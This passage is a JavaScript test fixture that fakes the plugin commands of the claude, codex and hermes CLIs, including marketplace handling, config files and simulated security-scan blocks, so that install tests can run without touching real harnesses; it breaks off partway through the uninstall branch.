// A stand-in for the claude and codex CLIs' plugin commands, put on PATH by the install tests so they never touch
// the machine's real harnesses. It answers with the shapes the real CLIs print (Claude Code 2.1.296, Codex 0.162.1),
// keeps its state in fake-harness.json in the harness's config folder (CLAUDE_CONFIG_DIR, CODEX_HOME), and appends
// every call to FAKE_HARNESS_LOG. FAKE_HARNESS_OLD=<claude,codex> makes one a CLI without plugin commands;
// FAKE_HARNESS_BROKEN=<claude,codex> one that installs but never resolves a plugin's skills. Claude also lists the
// account plugins claude.ai synced into <CLAUDE_CONFIG_DIR>/plugins/synced/<bucket>/<name>/ as <name>@synced, exactly
// as the real CLI does (version "unknown" unless the Claude manifest carries one), and answers details for them; a test
// switches one off through the state file's `synced` map ({ "<name>@synced": { enabled: false } }).
// Codex takes a marketplace from a local folder or from GitHub as `owner/repo`: the pretend GitHub is the folder
// FAKE_HARNESS_GITHUB, where <owner>/<repo> is a checkout of the library (its `.git-revision` file is the commit), cloned
// into <CODEX_HOME>/.tmp/marketplaces/<name> as the real CLI does; `marketplace upgrade` re-clones when the revision
// moved and reinstalls every plugin from it; `plugin add` copies the plugin into <CODEX_HOME>/plugins/cache/<mkt>/<id>/
// <version>; FAKE_HARNESS_FAIL_ADD=<ids> makes `plugin add` of those ids fail. The JSON shapes are the real CLI's.
// FAKE_HARNESS_FAIL_LIST=<claude,codex> makes `plugin list` fail (a CLI that cannot list its plugins);
// FAKE_HARNESS_FAIL_MARKETPLACE_LIST=<claude,codex> makes `plugin marketplace list` fail; FAKE_HARNESS_UPGRADE_ERRORS=<id,...>
// makes Codex's `marketplace upgrade` leave those plugins as they are and report one error each (exit 0, as the CLI);
// FAKE_HARNESS_FAIL_UNINSTALL=<id,...> makes `plugin uninstall <id>` (Codex: `plugin remove <id>`) fail for those ids.
// Codex's `debug prompt-input` lists each enabled plugin's skills except those whose agents/openai.yaml sets
// policy.allow_implicit_invocation: false, which the real one loads but keeps out of the model's skill list.
// Codex's global `-C <dir>` before a command is taken off (and logged); FAKE_HARNESS_CODEX_CONFIG=1 keeps the plugin
// switches in config.toml files as the real CLI does (see codexConfig below).
//
// The third host is hermes (`hermes plugins ...`, hermes-agent v0.21.6 shapes). Its state is Hermes's own files under
// HERMES_HOME, the ones the real CLI writes and the tool reads: plugins/<name>/ (copied from a pretend GitHub checkout
// under FAKE_HERMES_GITHUB/<owner>/<repo>/<ref or HEAD>/<subdir>), plugins/.install-metadata.json ({ pinned, revision,
// source: "<url>#<subdir>" } per name) and config.yaml (plugins.enabled, plugins.disabled). `install` refuses a name whose
// plugins/<name> is a link, a --ref that is not a 40-hex sha, and, after the security scan as the real one checks it, an
// existing name without --force (`Error: Plugin '<name>' already exists. ...` on stdout); --force without --ref over a
// pinned row keeps the prior pin, as the real one does; FAKE_HARNESS_FAIL_INSTALL=<names> makes those installs fail;
// FAKE_HARNESS_CAUTION=<names> gives them a caution scan verdict, which without --force and without a TTY blocks (the
// report and refusal printed as the real one prints them) and with --force installs saying nothing of it;
// FAKE_HARNESS_DANGEROUS=<names> a dangerous one, which no flag gets past; FAKE_HARNESS_WRONG_PIN=<names> records those
// installs at ffff... instead of the --ref. What the install prints through Rich wraps at COLUMNS (80 without it);
// FAKE_HARNESS_FAIL_ENABLE=<names> makes `enable` fail for those names and FAKE_HARNESS_FAIL_LIST (with hermes in it)
// makes `list` fail. `list --json` prints the rows the real CLI prints, a bundled one unless --no-bundled.
//
// Claude's local scope (Claude Code 2.1.302, observed against a temporary home): `--scope local` acts on the project
// the CLI runs in (the nearest folder at or above the working directory with .git, else the working directory) and
// writes that project's .claude/settings.local.json, keeping its other keys. `plugin marketplace add <dir> --scope local`
// declares extraKnownMarketplaces.<name> there (a directory source) and registers the marketplace for the user;
// `plugin install <id> --scope local` records an install for that project (state `local`: id -> [{ projectPath, dir }])
// and sets enabledPlugins.<id> true; `plugin uninstall <id> --scope local` takes the project's install back and deletes
// that key when it is there, leaving the file untouched otherwise, and fails with not_installed_at_scope when the
// project has none. `plugin list --json` rows carry each id's enablement in the running project: the local key, else
// the project's .claude/settings.json key, else the user state; one local row per project install, with projectPath.
// `plugin details <name>` (no @) names the copy the project loads: an enabled installed copy (user or this project's
// local install; the user copy first when both are on, as observed) over an enabled account copy. Help lists the local
// scope unless FAKE_HARNESS_NO_LOCAL_SCOPE has claude; FAKE_HARNESS_FAIL_LOCAL_INSTALL=<ids> makes those local installs
// fail.
import fs from "node:fs";
import path from "node:path";
import {spawnSync} from "node:child_process";
import YAML from "yaml";

const [host, ...given] = process.argv.slice(2);
// Codex's global `-C <dir>` (--cd): the folder a command acts in, taken off before the command's own words
const cd = host === "codex" && ["-C", "--cd"].includes(given[0]) ? path.resolve(given[1]) : null;
const args = cd ? given.slice(2) : given;
const has = (v, h) => (v ?? "").split(",").includes(h);
const home = host === "claude" ? process.env.CLAUDE_CONFIG_DIR : host === "hermes" ? process.env.HERMES_HOME : process.env.CODEX_HOME;
const file = path.join(home, "fake-harness.json");
const state = fs.existsSync(file) ? JSON.parse(fs.readFileSync(file, "utf8")) : { marketplaces: {}, plugins: {} };
const save = () => (fs.mkdirSync(home, { recursive: true }), fs.writeFileSync(file, JSON.stringify(state, null, 2)));
if (process.env.FAKE_HARNESS_LOG) fs.appendFileSync(process.env.FAKE_HARNESS_LOG, JSON.stringify([host, ...given]) + "\n");
const out = (v) => process.stdout.write((typeof v === "string" ? v : JSON.stringify(v, null, 2)) + "\n");
const fail = (m) => (process.stderr.write(m + "\n"), process.exit(1));
/**
 * What hermes prints through its Rich console: wrapped, as Rich wraps when stdout is not a terminal, at COLUMNS (80
 * without it), each line broken at the last space that fits.
 */
const rich = (text) => {
  const width = Number.parseInt(process.env.COLUMNS ?? "", 10) || 80;
  return text
    .split("\n")
    .flatMap((line) => {
      const rows = [];
      let row = null;
      for (const word of line.split(" ")) {
        if (row !== null && row.length + 1 + word.length > width) (rows.push(row), (row = word));
        else row = row === null ? word : `${row} ${word}`;
      }
      rows.push(row ?? "");
      return rows;
    })
    .join("\n");
};
const say = (text) => out(rich(text));
/** tools/skills_guard.py format_scan_report: the head line, the findings, a blank line, the decision */
const scanReport = (name, identifier, verdict, findings, decision) =>
  [`Scan: ${name} (${identifier}/community)  Verdict: ${verdict}`, ...findings, "", `Decision: BLOCKED — ${decision}`].join("\n");
/** plugins_cmd._scan_plugin_tree's PluginScanBlocked, as cmd_install prints it (stdout) before it exits 1 */
const blocked = (reason, report) => {
  say(`Blocked: Security scan blocked plugin install: ${reason}\n\n${report}\nReview the findings above. Install only plugins from sources you trust. (Scanning can be configured via plugins.scan_on_install in config.yaml.)`);
  process.exit(1);
};
// a flag's value is not a word: `plugin install play@x --scope local` has the words plugin, install, play@x
const VALUED = new Set(["--scope", "-s", "--ref", "--config", "--marketplace", "--registry", "--sparse"]);
const words = args.filter((a, i) => !a.startsWith("-") && !VALUED.has(args[i - 1]));
// "plugin marketplace add", "plugin install": the command's words, without its argument
const cmd = words.slice(0, words[1] === "marketplace" ? 3 : 2).join(" ");
// the value of a `--flag value` option, when given
const option = (flag) => (args.includes(flag) ? args[args.indexOf(flag) + 1] : undefined);
const scope = option("--scope") ?? option("-s");

// Claude's project files, for the project the CLI runs in
const projectDir = () => {
  for (let dir = process.cwd(); ; dir = path.dirname(dir)) {
    if (fs.existsSync(path.join(dir, ".git"))) return dir;
    if (path.dirname(dir) === dir) return process.cwd();
  }
};
const localFile = () => path.join(projectDir(), ".claude", "settings.local.json");
const readJson = (file) => (fs.existsSync(file) ? JSON.parse(fs.readFileSync(file, "utf8")) : null);
const editLocal = (edit) => {
  const file = localFile();
  const settings = readJson(file) ?? {};
  if (edit(settings) === false) return;
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, JSON.stringify(settings, null, 2) + "\n");
};
/** the id's enablement in the running project: the local key, else the project key, else `fallback` */
const enabledHere = (id, fallback) => {
  for (const file of [localFile(), path.join(projectDir(), ".claude", "settings.json")]) {
    const v = readJson(file)?.enabledPlugins?.[id];
    if (typeof v === "boolean") return v;
  }
  return fallback;
};
const samePlace = (a, b) => {
  try {
    return fs.realpathSync(a) === fs.realpathSync(b);
  } catch {
    return path.resolve(a) === path.resolve(b);
  }
};
const localRows = () =>
  Object.entries(state.local ?? {}).flatMap(([id, installs]) =>
    installs.map((i) => ({ id, version: "unknown", scope: "local", enabled: enabledHere(id, false), readFromFolder: i.dir, projectPath: i.projectPath })),
  );

if (host === "hermes") {
  hermes();
  process.exit(0);
}

const catalog = (root) =>
  JSON.parse(
    fs.readFileSync(
      path.join(root, host === "claude" ? ".claude-plugin" : ".agents/plugins", "marketplace.json"),
      "utf8",
    ),
  );
const skillsOf = (dir) => {
  const d = path.join(dir, "skills");
  return fs.existsSync(d) ? fs.readdirSync(d).filter((n) => fs.existsSync(path.join(d, n, "SKILL.md"))).sort() : [];
};
/** Codex: does the skill's agents/openai.yaml set policy.allow_implicit_invocation to false. */
const explicitOnly = (skillDir) => {
  try {
    return YAML.parse(fs.readFileSync(path.join(skillDir, "agents", "openai.yaml"), "utf8"))?.policy?.allow_implicit_invocation === false;
  } catch {
    return false;
  }
};
const resolve = (id) => {
  const at = id.lastIndexOf("@");
  const [name, mkt] = [id.slice(0, at), id.slice(at + 1)];
  const root = state.marketplaces[mkt];
  if (!root) fail(host === "codex" ? `Error: plugin \`${name}\` was not found in marketplace \`${mkt}\`` : `marketplace ${mkt} is not configured`);
  const entry = catalog(root).plugins.find((p) => p.name === name);
  if (!entry) fail(host === "codex" ? `Error: plugin \`${name}\` was not found in marketplace \`${mkt}\`` : `plugin ${name} was not found in marketplace ${mkt}`);
  return { name, mkt, dir: path.resolve(root, entry.source) };
};
const codexVersion = (dir) => JSON.parse(fs.readFileSync(path.join(dir, ".codex-plugin", "plugin.json"), "utf8")).version ?? null;
// Codex: where a marketplace was added from; a marketplace registered before this fake knew sources is a local folder
const sourceOf = (name) => state.sources?.[name] ?? { sourceType: "local", source: state.marketplaces[name] };
// the pretend GitHub: <FAKE_HARNESS_GITHUB>/<owner>/<repo> is the clone `owner/repo` or its Git URL would give
const githubClone = (ownerRepo) => {
  const m = /^(?:https:\/\/github\.com\/)?([\w.-]+)\/([\w.-]+?)(?:\.git)?(?:@[\w.-]+)?$/.exec(ownerRepo);
  const base = process.env.FAKE_HARNESS_GITHUB;
  if (!m || !base) return null;
  const dir = path.join(base, m[1], m[2]);
  return fs.existsSync(dir) ? { owner: m[1], repo: m[2], dir } : null;
};
const revisionOf = (clone) => {
  try {
    return fs.readFileSync(path.join(clone, ".git-revision"), "utf8").trim();
  } catch {
    return "0";
  }
};
const snapshotOf = (name) => path.join(home, ".tmp", "marketplaces", name);
const clone = (from, to) => {
  fs.rmSync(to, { recursive: true, force: true });
  fs.mkdirSync(path.dirname(to), { recursive: true });
  fs.cpSync(from, to, { recursive: true });
};
// Codex installs a Git marketplace's plugin into its cache, keyed by the manifest's version, as the real CLI does; a
// local marketplace's plugin is read in place here (the install tests compare paths with the library's built folder)
const codexInstall = (p, enabled) => {
  const version = codexVersion(p.dir);
  let dir = p.dir;
  if (sourceOf(p.mkt).sourceType === "git" || codexConfig) {
    dir = path.join(home, "plugins", "cache", p.mkt, p.name, version ?? "unversioned");
    clone(p.dir, dir);
  }
  return { version, enabled, dir, skills: skillsOf(dir) };
};
// FAKE_HARNESS_CODEX_CONFIG=1: Codex's config.toml as codex-cli 0.163.0 keeps it (observed against a temporary
// CODEX_HOME): `plugin add` copies a local marketplace's plugin into plugins/cache/<mkt>/<name>/<version>/ as well (a
// second add replaces that copy whole) and sets [plugins."<id>"] enabled = true in <CODEX_HOME>/config.toml, in place
// when the table is there (its comments kept), so an add switches a disabled copy back on; `plugin remove` takes the
// table and the plugin's whole cache folder out, whether or not a marketplace still carries it, and answers the same
// when nothing was there (codex-cli 0.156.1); `plugin list` reports the user config's switch only, and leaves out a
// plugin its registered marketplace's catalog no longer carries (codex-cli 0.156.1 and 0.174.0), which `debug
// prompt-input` still loads; `debug prompt-input` lists the copies that are on once
// each trusted project's .codex/config.toml, from the -C folder (else the cwd) up, nearest last, is laid over the user
// config. [projects."<path>"] trust_level = "trusted" in the user config trusts that folder and every folder under it;
// an untrusted project's file is ignored. A table named twice makes Codex refuse the file, and so does this fake.
const codexConfig = host === "codex" && !!process.env.FAKE_HARNESS_CODEX_CONFIG;
const userToml = () => path.join(home, "config.toml");
/**
 * no registered marketplace has dropped <name>@<marketplace>: its catalog carries it, or the marketplace is one Codex
 * never added (the ChatGPT account's and workspace's, which it lists all the same), or the folder has no catalog file
 */
const carried = (id) => {
  const at = id.lastIndexOf("@");
  const root = state.marketplaces[id.slice(at + 1)];
  if (!root) return true;
  try {
    return catalog(root).plugins.some((p) => p.name === id.slice(0, at));
  } catch {
    return true;
  }
};
// a basic string's escapes as TOML reads them (JSON's, for what a config holds: "D:\\a" is D:\a); a literal one as is
const unquote = (k) => {
  const t = k.trim();
  return /^".*"$/.test(t) ? JSON.parse(t) : t.replace(/^'(.*)'$/, "$1");
};
const readToml = (file) => {
  const text = fs.existsSync(file) ? fs.readFileSync(file, "utf8") : "";
  const plugins = {};
  const trusted = [];
  const seen = new Set();
  let table = "";
  for (const line of text.split(/\r?\n/)) {
    const h = /^\s*\[\s*([^\]]+?)\s*\]\s*(?:#.*)?$/.exec(line);
    if (h) {
      table = h[1].replace(/\s*\.\s*/g, ".");
      if (seen.has(table)) fail(`Error loading config.toml: ${file}: duplicate key \`${table}\``);
      seen.add(table);
      continue;
    }
    const plugin = /^plugins\.("[^"]*"|[\w-]+)$/.exec(table);
    const enabled = /^\s*enabled\s*=\s*(true|false)\b/.exec(line);
    if (plugin && enabled) plugins[unquote(plugin[1])] = enabled[1] === "true";
    const project = /^projects\.("[^"]*"|'[^']*')$/.exec(table);
    if (project && /^\s*trust_level\s*=\s*"trusted"/.test(line)) trusted.push(unquote(project[1]));
  }
  return { text, plugins, trusted };
};
const tableAt = (lines, id) => {
  const at = lines.findIndex((l) => l.trim().replace(/\s*#.*$/, "") === `[plugins.${JSON.stringify(id)}]`);
  if (at < 0) return null;
  const next = lines.findIndex((l, i) => i > at && /^\s*\[/.test(l));
  return { at, end: next < 0 ? lines.length : next };
};
const enableInUserConfig = (id) => {
  const text = readToml(userToml()).text;
  const lines = text.split("\n");
  const t = tableAt(lines, id);
  if (!t) {
    fs.mkdirSync(home, { recursive: true });
    const head = text && !text.endsWith("\n") ? `${text}\n` : text;
    fs.writeFileSync(userToml(), `${head}${head.trim() ? "\n" : ""}[plugins.${JSON.stringify(id)}]\nenabled = true\n`);
    return;
  }
  const e = lines.findIndex((l, i) => i > t.at && i < t.end && /^\s*enabled\s*=/.test(l));
  if (e >= 0) lines[e] = lines[e].replace(/^(\s*enabled\s*=\s*)(true|false)/, "$1true");
  else lines.splice(t.at + 1, 0, "enabled = true");
  fs.writeFileSync(userToml(), lines.join("\n"));
};
const dropFromUserConfig = (id) => {
  const lines = readToml(userToml()).text.split("\n");
  const t = tableAt(lines, id);
  if (!t) return;
  lines.splice(t.at, t.end - t.at);
  fs.writeFileSync(userToml(), lines.join("\n"));
};
const realOr = (p) => {
  try {
    return fs.realpathSync(p);
  } catch {
    return path.resolve(p);
  }
};
/** each plugin id's switch: the user config's, with each trusted project file from the -C folder (or cwd) up laid over it */
const switches = () => {
  const user = readToml(userToml());
  const trusted = (dir) =>
    user.trusted.some((t) => {
      const rel = path.relative(realOr(t), realOr(dir));
      return rel === "" || (!rel.startsWith("..") && !path.isAbsolute(rel));
    });
  const layers = [];
  for (let dir = cd ?? process.cwd(); ; dir = path.dirname(dir)) {
    const f = path.join(dir, ".codex", "config.toml");
    if (realOr(f) !== realOr(userToml()) && fs.existsSync(f) && trusted(dir)) layers.unshift(f);
    if (path.dirname(dir) === dir) break;
  }
  return Object.assign({ ...user.plugins }, ...layers.map((f) => readToml(f).plugins));
};

// the account plugins: every folder under plugins/synced/<bucket>/, the bucket's manifest.json and *.meta.json skipped
const synced = () => {
  const root = path.join(home, "plugins", "synced");
  if (host !== "claude" || !fs.existsSync(root)) return [];
  const out = [];
  for (const bucket of fs.readdirSync(root).sort()) {
    const dir = path.join(root, bucket);
    if (bucket.startsWith(".") || !fs.statSync(dir).isDirectory()) continue;
    for (const name of fs.readdirSync(dir).sort()) {
      const installPath = path.join(dir, name);
      if (name.startsWith(".") || !fs.statSync(installPath).isDirectory()) continue;
      let version = "unknown";
      try {
        version = JSON.parse(fs.readFileSync(path.join(installPath, ".claude-plugin", "plugin.json"), "utf8")).version ?? "unknown";
      } catch {
        /* no Claude manifest, or none with a version */
      }
      const enabled = state.synced?.[`${name}@synced`]?.enabled ?? true;
      out.push({ id: `${name}@synced`, version, scope: "synced", enabled, installPath });
    }
  }
  return out;
};

if (args[0] === "plugin" && args.includes("--help")) {
  if (cmd === "plugin update" && process.env.FAKE_HARNESS_NO_UPDATE) fail("unknown command update");
  if (has(process.env.FAKE_HARNESS_OLD, host)) out(`Usage: ${host} [options] [prompt]`);
  else out(`Usage: ${host} plugin [command]\n\nCommands:\n  install  update  list  marketplace  uninstall\n${has(process.env.FAKE_HARNESS_NO_WRITE_JSON, host) ? "" : "Options:\n  --json  Print machine-readable result"}${host === "claude" && !has(process.env.FAKE_HARNESS_NO_LOCAL_SCOPE, host) ? "\n  -s, --scope <scope>  Installation scope: user, project, or local" : ""}`);
} else if (has(process.env.FAKE_HARNESS_OLD, host)) {
  fail(`unknown command ${args.join(" ")}`);
} else if (host === "codex" && words[0] === "login" && words[1] === "status") {
  // the real codex prints its sign-in to stderr: "Logged in using ChatGPT", "Logged in using an API key - …", or
  // "Not logged in" with exit 1; the pretend one keeps it in its state as `login` (codexLogin in test/machine.ts)
  if (state.login === "chatgpt") process.stderr.write("Logged in using ChatGPT\n");
  else if (state.login === "api-key") process.stderr.write("Logged in using an API key - sk-****\n");
  else fail("Not logged in");
} else if (cmd === "plugin marketplace list") {
  if (has(process.env.FAKE_HARNESS_FAIL_MARKETPLACE_LIST, host)) fail("fixture marketplace list failed");
  const rows = Object.entries(state.marketplaces);
  out(
    host === "claude"
      ? rows.map(([name, p]) =>
          state.sources?.[name]?.sourceType === "github"
            ? { name, source: "github", repo: state.sources[name].source, installLocation: p }
            : { name, source: "directory", path: p, installLocation: p },
        )
      : {
          marketplaces: rows.map(([name, root]) => {
            const { sourceType, source } = sourceOf(name);
            return { name, root, marketplaceSource: { sourceType, source } };
          }),
        },
  );
} else if (cmd === "plugin marketplace add") {
  if (has(process.env.FAKE_HARNESS_NO_WRITE_JSON, host) && args.includes("--json")) fail("unknown option '--json'");
  if (has(process.env.FAKE_HARNESS_FAIL_MARKETPLACE, host)) {
    out("registry provider context");
    fail("fixture registry registration denied");
  }
  let root = path.resolve(words[3]);
  let source = { sourceType: "local", source: root };
  let gh = null;
  if (!fs.existsSync(root)) {
    // not a folder here: owner/repo (or a Git URL) on the pretend GitHub, snapshotted like the real CLI's git clone
    gh = githubClone(words[3]);
    if (!gh) fail(`Error: failed to clone https://github.com/${words[3].replace(/\.git$/, "")}.git`);
    if (has(process.env.FAKE_HARNESS_FAIL_GITHUB_ADD, `${gh.owner}/${gh.repo}`)) fail(`fixture: cannot fetch ${gh.owner}/${gh.repo}`);
    // the revision is compared only by upgrade, so the first upgrade after an add re-clones (the real CLI does too);
    // Claude Code names an owner/repo source github and lists its repo
    source =
      host === "codex"
        ? { sourceType: "git", source: `https://github.com/${gh.owner}/${gh.repo}.git`, revision: null }
        : { sourceType: "github", source: `${gh.owner}/${gh.repo}` };
  }
  const name = catalog(gh ? gh.dir : root).name;
  if (host === "claude" && state.marketplaces[name] && gh && state.sources?.[name]?.source !== source.source)
    // as Claude Code: another source of a name already added is refused until that marketplace is removed
    fail(`Marketplace "${name}" is already added from a different source. To use this source instead, remove that marketplace first with /plugin marketplace remove ${name}.`);
  if (host === "codex" && state.marketplaces[name]) {
    // as codex 0.162.1: the same source again is already added (exit 0, nothing changed); a Git source over a local
    // registration replaces it in place; any other source of the name is refused until the old one is removed
    const prev = sourceOf(name);
    if (prev.sourceType === source.sourceType && prev.source === source.source) {
      out({ marketplaceName: name, installedRoot: state.marketplaces[name], alreadyAdded: true });
      process.exit(0);
    }
    if (!(prev.sourceType === "local" && source.sourceType === "git"))
      fail(`Error: marketplace '${name}' is already added from a different source; remove it before adding this source`);
  }
  if (gh) {
    root = snapshotOf(name);
    clone(gh.dir, root);
  }
  state.marketplaces[name] = root;
  if (host === "codex" || gh) (state.sources ??= {})[name] = source;
  save();
  if (host === "claude" && scope === "local")
    editLocal((s) => {
      s.extraKnownMarketplaces ??= {};
      s.extraKnownMarketplaces[name] = { source: { source: "directory", path: root } };
    });
  out(host === "claude" ? { outcome: "ok", marketplace: name } : { marketplaceName: name, installedRoot: root, alreadyAdded: false });
} else if (cmd === "plugin marketplace remove") {
  if (has(process.env.FAKE_HARNESS_NO_WRITE_JSON, host) && args.includes("--json")) fail("unknown option '--json'");
  if (!state.marketplaces[words[3]])
    fail(host === "codex" ? `Error: marketplace \`${words[3]}\` is not configured or installed` : `marketplace ${words[3]} is not configured`);
  const root = state.marketplaces[words[3]];
  delete state.marketplaces[words[3]];
  // Claude's remove cascades to the marketplace's plugins; Codex's does not: its [plugins] entries and caches stay
  if (host === "claude")
    for (const id of Object.keys(state.plugins)) if (id.endsWith(`@${words[3]}`)) delete state.plugins[id];
  const source = sourceOf(words[3]);
  if (state.sources) delete state.sources[words[3]];
  save();
  out(host === "claude" ? { outcome: "ok" } : { marketplaceName: words[3], installedRoot: source.sourceType === "git" ? root : null });
} else if (host === "codex" && cmd === "plugin marketplace upgrade") {
  // refresh every Git marketplace named (or all of them): a new revision on the pretend GitHub is cloned over the
  // snapshot and every plugin installed from it is reinstalled from the new snapshot
  const names = words[3] ? [words[3]] : Object.keys(state.marketplaces).filter((n) => sourceOf(n).sourceType === "git");
  const upgraded = [];
  const errors = [];
  for (const name of names) {
    if (!state.marketplaces[name]) fail(`Error: marketplace \`${name}\` is not configured or installed`);
    const src = sourceOf(name);
    if (src.sourceType !== "git") fail(`Error: marketplace \`${name}\` is not configured as a Git marketplace`);
    const gh = githubClone(src.source);
    if (!gh) fail(`Error: failed to fetch ${src.source}`);
    const revision = revisionOf(gh.dir);
    if (revision === src.revision && !process.env.FAKE_HARNESS_UPGRADE_ALWAYS) continue;
    clone(gh.dir, state.marketplaces[name]);
    src.revision = revision;
    state.sources[name] = src;
    upgraded.push(state.marketplaces[name]);
    for (const [id, p] of Object.entries(state.plugins)) {
      if (!id.endsWith(`@${name}`)) continue;
      if (has(process.env.FAKE_HARNESS_UPGRADE_ERRORS, id)) {
        errors.push(`Error: failed to install plugin \`${id}\`: fixture upgrade denied`);
        continue;
      }
      const entry = catalog(state.marketplaces[name]).plugins.find((x) => x.name === id.slice(0, id.lastIndexOf("@")));
      if (!entry) continue; // no longer in the catalog: the cache stays as it was
      state.plugins[id] = codexInstall({ name: entry.name, mkt: name, dir: path.resolve(state.marketplaces[name], entry.source) }, p.enabled);
    }
  }
  save();
  if (args.includes("--json")) out({ selectedMarketplaces: names, upgradedRoots: upgraded, errors });
  else for (const name of names) out(upgraded.includes(state.marketplaces[name]) ? `Upgraded marketplace \`${name}\`.` : `Marketplace \`${name}\` is already up to date.`);
} else if (cmd === "plugin list") {
  if (has(process.env.FAKE_HARNESS_FAIL_LIST, host)) fail("fixture plugin list failed");
  const rows = Object.entries(state.plugins).filter(([id]) => !codexConfig || carried(id));
  const userSwitch = codexConfig ? readToml(userToml()).plugins : {};
  out(
    host === "claude"
      ? [
          ...rows.map(([id, p]) => ({ id, version: p.version, scope: "user", enabled: enabledHere(id, p.enabled),
            ...(process.env.FAKE_HARNESS_CACHE ? {installPath: p.dir} : {readFromFolder: p.dir}) })),
          ...localRows(),
          ...synced().map((s) => ({ ...s, enabled: enabledHere(s.id, s.enabled) })),
        ]
      : {
          installed: rows.map(([id, p]) => {
            const name = id.slice(0, id.lastIndexOf("@"));
            const mkt = id.slice(id.lastIndexOf("@") + 1);
            const { sourceType, source } = sourceOf(mkt);
            return {
              pluginId: id,
              name,
              marketplaceName: mkt,
              version: p.version ?? null,
              installed: p.installed !== false,
              enabled: p.installed !== false && (userSwitch[id] ?? p.enabled),
              source: { source: "local", path: p.source ?? p.dir },
              marketplaceSource: { sourceType, source: source ?? null },
              installPolicy: "AVAILABLE",
              authPolicy: "ON_USE",
            };
          }),
          available: [],
        },
  );
} else if (host === "claude" && cmd === "plugin install" && scope === "local") {
  if (has(process.env.FAKE_HARNESS_FAIL_LOCAL_INSTALL, words[2])) fail(`fixture local install denied: ${words[2]}`);
  const p = resolve(words[2]);
  const installs = ((state.local ??= {})[words[2]] ??= []);
  const project = projectDir();
  if (installs.some((i) => samePlace(i.projectPath, project))) {
    out({ command: "install", outcome: "ok", pluginId: words[2], scope: "local", message: "already installed" });
    process.exit(0);
  }
  installs.push({ projectPath: project, dir: p.dir });
  save();
  editLocal((s) => {
    s.enabledPlugins ??= {};
    s.enabledPlugins[words[2]] = true;
  });
  out({ command: "install", outcome: "ok", pluginId: words[2], scope: "local" });
} else if (host === "claude" && cmd === "plugin uninstall" && scope === "local") {
  if (has(process.env.FAKE_HARNESS_FAIL_UNINSTALL, words[2])) fail(`fixture uninstall denied: ${words[2]}`);
  const installs = state.local?.[words[2]] ?? [];
  const project = projectDir();
  if (!installs.some((i) => samePlace(i.projectPath, project))) {
    out({ command: "uninstall", outcome: "failed", plugin: words[2], scope: "local", failureCode: "not_installed_at_scope" });
    fail(`✘ Failed to uninstall plugin "${words[2]}": Plugin "${words[2]}" is not installed in local scope.`);
  }
  state.local[words[2]] = installs.filter((i) => !samePlace(i.projectPath, project));
  if (!state.local[words[2]].length) delete state.local[words[2]];
  save();
  editLocal((s) => {
    if (s.enabledPlugins?.[words[2]] === undefined) return false;
    delete s.enabledPlugins[words[2]];
  });
  out({ command: "uninstall", outcome: "ok", pluginId: words[2], scope: "local" });
} else if (host === "claude" && cmd === "plugin details" && !words[2]?.includes("@")) {
  const name = words[2];
  const project = projectDir();
  const named = (id) => id.slice(0, id.lastIndexOf("@")) === name;
  const installed = [
    ...Object.entries(state.plugins).filter(([id, p]) => named(id) && enabledHere(id, p.enabled)).map(([id, p]) => ({ id, dir: p.dir })),
    ...Object.entries(state.local ?? {})
      .filter(([id]) => named(id) && enabledHere(id, false))
      .flatMap(([id, installs]) => installs.filter((i) => samePlace(i.projectPath, project)).map((i) => ({ id, dir: i.dir }))),
  ];
  const account = synced().filter((s) => named(s.id) && enabledHere(s.id, s.enabled)).map((s) => ({ id: s.id, dir: s.installPath }));
  const loads = installed[0] ?? account[0];
  if (!loads) fail(`Plugin "${name}" not found.`);
  const skills = skillsOf(loads.dir);
  out(`${name}\n  Source: ${loads.id}\n\nComponent inventory\n  Skills (${skills.length})  ${skills.join(", ")}\n  Agents (0)`);
} else if ((host === "claude" && ["plugin install", "plugin update"].includes(cmd)) || (host === "codex" && cmd === "plugin add")) {
  if (has(process.env.FAKE_HARNESS_NO_WRITE_JSON, host) && args.includes("--json")) fail("unknown option '--json'");
  if (host === "codex" && has(process.env.FAKE_HARNESS_FAIL_ADD, words[2])) {
    out(`add provider context: ${words[2]}`);
    fail(`Error: fixture add denied: ${words[2]}`);
  }
  const p = resolve(words[2]);
  const at = state.plugins[words[2]];
  // Native Claude install leaves an existing cache untouched; only update rebuilds it.
  if (host === "claude" && cmd === "plugin install" && at) {
    out({ outcome: "ok", message: "already installed" });
    process.exit(0);
  }
  if (cmd === "plugin update") {
    if (has(process.env.FAKE_HARNESS_FAIL_UPDATE, words[2])) {
      out(`update provider context: ${words[2]}`);
      fail(`fixture update denied: ${words[2]}`);
    }
    if (process.env.FAKE_HARNESS_STALE_UPDATE) {
      out({ outcome: "ok", message: "already up to date" });
      process.exit(0);
    }
  }
  if (host === "codex") {
    // idempotent: a second add answers the same JSON
    const installed = codexInstall(p, at?.enabled ?? true);
    state.plugins[words[2]] = { ...installed, source: p.dir };
    save();
    if (codexConfig) enableInUserConfig(words[2]);
    out({ pluginId: words[2], name: p.name, marketplaceName: p.mkt, version: installed.version, installedPath: installed.dir, authPolicy: "ON_USE" });
    process.exit(0);
  }
  const version = process.env.FAKE_HARNESS_CACHE
        ? spawnSync("git", ["-C", state.marketplaces[p.mkt], "rev-parse", "--short=12", "HEAD"], {encoding:"utf8"}).stdout.trim()
        : "c69993a67bba";
  let dir = p.dir;
  if (process.env.FAKE_HARNESS_CACHE) {
    dir = path.join(home, "cache", p.mkt, p.name, version);
    fs.cpSync(p.dir, dir, { recursive: true });
  }
  state.plugins[words[2]] = {
    version,
    enabled: cmd === "plugin update" && process.env.FAKE_HARNESS_DISABLED_UPDATE ? false : at?.enabled ?? true,
    dir,
    skills: skillsOf(dir),
  };
  save();
  out({ outcome: "ok", pluginId: words[2] });
} else if ((host === "claude" && cmd === "plugin uninstall") || (host === "codex" && cmd === "plugin remove")) {
  if (has(process.env.FAKE_HARNESS_NO_WRITE_JSON, host) && args.includes("--json")) fail("unknown option '--json'");
  if (has(process.env.FAKE_HARNESS_FAIL_UNINSTALL, words[2])) fail(`fixture uninstall denied: ${words[2]}`);
  if (!state.plugins[words[2]] && !codexConfig) fail(`plugin ${words[2]} not found in installed plugins`);
  const p = state.plugins[words[2]] ?? {};
  delete state.plugins[words[2]];
  save();
  if (host === "codex") {
    const at = words[2].lastIndexOf("@");
    // removes the [plugins] entry and the cache version folder
    if (p.dir && p.dir.startsWith(path.join(home, "plugins", "cache"))) fs.rmSync(p.dir, { recursive: true, force: true });
    if (codexConfig) {
      fs.rmSync(path.join(home, "plugins", "cache", words[2].slice(at + 1), words[2].slice(0, at)), { recursive: true, force: true });
